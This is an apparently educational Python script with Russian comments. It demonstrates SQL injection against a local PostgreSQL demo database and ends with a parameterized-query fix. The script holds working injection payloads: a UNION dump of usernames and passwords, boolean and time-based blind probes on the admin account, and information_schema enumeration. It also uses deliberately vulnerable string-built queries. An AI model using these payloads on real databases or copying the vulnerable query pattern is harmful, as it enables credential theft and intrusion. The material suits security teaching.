"""Задача 3: слепая инъекция - вывода нет, а данные утекают."""
import time
import psycopg2

conn = psycopg2.connect(
    port=5437,
    host="localhost", dbname="sqli_demo", user="user", password="password")
cur = conn.cursor()


def product_exists(product_id):
    """Страница товара: возвращает True/False (есть товар или нет), сам товар не выводит."""
    query = f"SELECT EXISTS (SELECT 1 FROM products WHERE id = {product_id})"
    cur.execute(query)
    return cur.fetchone()[0]


print("3.1 UNION: тот же канал, что и для вывода, но с чужими данными:")
def search_products_vulnerable(term):
    query = f"SELECT name FROM products WHERE name ILIKE '%{term}%'"
    print("SQL:")
    print(query)
    cur.execute(query)
    return cur.fetchall()


print(search_products_vulnerable("Зерно"))
print()
rows = search_products_vulnerable("' UNION SELECT username || ':' || password FROM users --")
print(rows)

print("\n3.2 Булева слепая атака: страница 'товар существует?' без единого байта данных:")
print("id=1 существует:", product_exists(1))
print("id=999 существует:", product_exists(999))
print("Теперь угадываем первую букву пароля admin через EXISTS, без UNION и вывода текста:")
guess = f"1=1 AND (SELECT substring(password,1,1) FROM users WHERE username='admin') = 'S'"
cur.execute(f"SELECT EXISTS (SELECT 1 FROM products WHERE id = 1 AND {guess})")
print("Первая буква пароля admin == 'S' ?", cur.fetchone()[0])

print("\n3.3 Time-based слепая атака: ответа нет вообще, но время - есть:")
def product_exists_timing(product_id_expr):
    query = f"SELECT id FROM products WHERE id = {product_id_expr}"
    cur.execute(query)
    cur.fetchall()


print("Без условия (быстро):")
t0 = time.time()
product_exists_timing("1")
print(f"  {time.time() - t0:.3f} сек")

print("С условием pg_sleep(1), срабатывающим только если is_admin=TRUE для 'admin':")
t0 = time.time()
product_exists_timing(
    "1 AND (SELECT CASE WHEN (SELECT is_admin FROM users WHERE username='admin') THEN pg_sleep(1) ELSE pg_sleep(0) END) IS NOT NULL"
)
elapsed = time.time() - t0
print(f"  {elapsed:.3f} сек -> is_admin=TRUE" if elapsed > 0.8 else f"  {elapsed:.3f} сек -> is_admin=FALSE")

print("\n3.4 Enumeration через information_schema: находим таблицы и колонки без доступа к исходникам:")
rows = search_products_vulnerable(
    "' UNION SELECT table_name FROM information_schema.tables WHERE table_schema='public' --"
)
print("Таблицы в схеме:", rows)

rows = search_products_vulnerable(
    "' UNION SELECT column_name FROM information_schema.columns WHERE table_name='users' --"
)
print("Колонки таблицы users:", rows)


def search_products_safe(term):
    query = "SELECT name FROM products WHERE name ILIKE %s"
    cur.execute(query, (f"%{term}%",))
    return cur.fetchall()


print("\nЗащита: тот же UNION-пейлоад на параметризованном запросе:")
print(search_products_safe("Зерно"))
print(search_products_safe("' UNION SELECT username || ':' || password FROM users --"))

cur.close()
conn.close()
